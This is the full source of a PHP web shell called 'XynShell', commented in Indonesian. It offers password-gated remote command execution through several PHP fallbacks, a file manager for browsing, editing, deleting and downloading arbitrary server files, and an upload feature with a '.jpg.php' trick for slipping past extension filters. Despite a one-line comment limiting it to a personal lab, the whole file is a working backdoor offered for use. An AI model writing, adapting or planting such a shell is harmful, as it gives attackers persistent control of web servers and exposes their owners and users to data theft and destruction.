<?php
/*
 * XynShell - Full File Manager Edition
 * (Hanya untuk lingkungan uji lokal/lab milik sendiri)
 */

error_reporting(0);
set_time_limit(0);
ini_set('display_errors', 0);

// Password untuk login shell
$auth = 'NightStrom404_Admin!@#';

if (!isset($_COOKIE['xy_auth']) || $_COOKIE['xy_auth'] !== md5($auth)) {
    if (isset($_POST['p']) && $_POST['p'] === $auth) {
        setcookie('xy_auth', md5($auth), time() + 3600, '/');
        header('Location: ?');
        exit;
    }
    echo '<html><body style="background:#000;color:#0f0;font-family:monospace;padding:40px">';
    echo '<h2>XynShell Full Access</h2>';
    echo '<form method="post"><input type="password" name="p" placeholder="Password" style="padding:8px;background:#111;color:#0f0;border:1px solid #0f0">';
    echo '<button type="submit" style="padding:8px;background:#0f0;color:#000;border:0">Masuk</button></form>';
    echo '</body></html>';
    exit;
}

// Fitur Navigasi Direktori
$dir = $_GET['dir'] ?? getcwd();
if (!is_dir($dir)) { $dir = getcwd(); }
$dir = rtrim($dir, '/\\');

// Fitur Edit File
$msg = '';
if (isset($_POST['save_file']) && isset($_POST['file_path'])) {
    $file = $_POST['file_path'];
    $content = $_POST['content'];
    if (@file_put_contents($file, $content) !== false) {
        $msg = "File berhasil disimpan: " . htmlspecialchars($file);
    } else {
        $msg = "Gagal menyimpan file (Permission Denied).";
    }
}

// Fitur Hapus File/Folder
if (isset($_GET['del'])) {
    $target = $_GET['del'];
    if (is_dir($target)) {
        @rmdir($target);
        $msg = "Folder dihapus: " . htmlspecialchars($target);
    } else {
        @unlink($target);
        $msg = "File dihapus: " . htmlspecialchars($target);
    }
}

// Fitur Upload File
if (isset($_FILES['f'])) {
    $filename = $_FILES['f']['name'];
    if (isset($_POST['bypass_ext'])) {
        $filename = str_replace('.php', '.jpg.php', $filename);
    }
    $target = $dir . '/' . basename($filename);
    if (move_uploaded_file($_FILES['f']['tmp_name'], $target)) {
        $msg = 'Uploaded: ' . basename($filename);
    } else {
        $msg = 'Upload gagal';
    }
}

// Command Execution
$out = '';
if (isset($_POST['cmd']) && !empty($_POST['cmd'])) {
    $cmd = $_POST['cmd'];
    if (function_exists('shell_exec')) { $out = @shell_exec($cmd . ' 2>&1'); }
    elseif (function_exists('system')) { ob_start(); @system($cmd . ' 2>&1'); $out = ob_get_clean(); }
    elseif (function_exists('passthru')) { ob_start(); @passthru($cmd . ' 2>&1'); $out = ob_get_clean(); }
    elseif (function_exists('popen')) { $h = @popen($cmd . ' 2>&1', 'r'); if ($h) { while (!feof($h)) $out .= fread($h, 4096); pclose($h); } }
    elseif (function_exists('proc_open')) { $d = [['pipe','r'],['pipe','w'],['pipe','w']]; $p = @proc_open($cmd, $d, $pipes); if (is_resource($p)) { $out = stream_get_contents($pipes[1]); fclose($pipes[1]); fclose($pipes[2]); proc_close($p); } }
}
?>
<!DOCTYPE html>
<html>
<head>
<title>XynShell File Manager</title>
<style>
body { background:#000; color:#0f0; font-family:monospace; padding:20px; margin:0; }
input, textarea, button, select { background:#111; color:#0f0; border:1px solid #0f0; padding:8px; font-family:monospace; }
pre { background:#111; padding:10px; border:1px solid #0f0; overflow:auto; max-height:400px; }
table { border-collapse:collapse; width:100%; margin-top:10px; }
th, td { border:1px solid #0f0; padding:6px; text-align:left; }
a { color:#0ff; text-decoration:none; }
a:hover { text-decoration:underline; }
.msg { color:#ff0; font-weight:bold; margin:10px 0; }
</style>
</head>
<body>
<h2>XynShell (Full File Manager)</h2>

<?php if ($msg): ?><div class="msg"><?=htmlspecialchars($msg)?></div><?php endif; ?>

<h3>[ Command Execution ]</h3>
<form method="post">
<input type="text" name="cmd" placeholder="ls -la" style="width:70%" value="<?=htmlspecialchars($_POST['cmd'] ?? '')?>">
<button type="submit">Run</button>
</form>
<?php if ($out): ?><pre><?=htmlspecialchars($out)?></pre><?php endif; ?>

<h3>[ Upload File ]</h3>
<form method="post" enctype="multipart/form-data">
<input type="file" name="f">
<label><input type="checkbox" name="bypass_ext" value="1"> Bypass (tambah .jpg.php)</label>
<button type="submit">Upload</button>
</form>

<h3>[ Directory: <?=htmlspecialchars($dir)?> ]</h3>
<form method="get">
<input type="text" name="dir" value="<?=htmlspecialchars($dir)?>" style="width:70%">
<button type="submit">Go</button>
</form>

<table>
<tr><th>Name</th><th>Size</th><th>Actions</th></tr>
<?php
$parent = dirname($dir);
echo '<tr><td><a href="?dir='.urlencode($parent).'">.. (Parent Directory)</a></td><td>-</td><td>-</td></tr>';

$files = @scandir($dir);
if ($files) {
    foreach ($files as $f) {
        if ($f === '.' || $f === '..') continue;
        $path = $dir . '/' . $f;
        $size = is_dir($path) ? '-' : round(filesize($path)/1024, 2) . ' KB';
        
        echo '<tr>';
        if (is_dir($path)) {
            echo '<td><a href="?dir='.urlencode($path).'">[DIR] '.htmlspecialchars($f).'</a></td>';
        } else {
            echo '<td>'.htmlspecialchars($f).'</td>';
        }
        echo '<td>'.$size.'</td>';
        echo '<td>';
        if (!is_dir($path)) {
            echo '<a href="?dir='.urlencode($dir).'&edit='.urlencode($path).'">[edit]</a> ';
            echo '<a href="?dir='.urlencode($dir).'&dl='.urlencode($path).'">[dl]</a> ';
        }
        echo '<a href="?dir='.urlencode($dir).'&del='.urlencode($path).'" onclick="return confirm(\'Yakin hapus?\')">[del]</a>';
        echo '</td></tr>';
    }
}
?>
</table>

<?php if (isset($_GET['edit']) && file_exists($_GET['edit'])): ?>
    <?php $file_to_edit = $_GET['edit']; $content = @file_get_contents($file_to_edit); ?>
    <h3>[ Edit File: <?=htmlspecialchars($file_to_edit)?> ]</h3>
    <form method="post">
        <input type="hidden" name="file_path" value="<?=htmlspecialchars($file_to_edit)?>">
        <textarea name="content" style="width:100%; height:400px;"><?=htmlspecialchars($content)?></textarea><br><br>
        <button type="submit" name="save_file">Simpan Perubahan</button>
    </form>
<?php endif; ?>

<?php if (isset($_GET['dl']) && file_exists($_GET['dl'])): ?>
    <?php
    $f = $_GET['dl'];
    header('Content-Type: application/octet-stream');
    header('Content-Disposition: attachment; filename="' . basename($f) . '"');
    readfile($f); exit;
    ?>
<?php endif; ?>

</body>
</html>
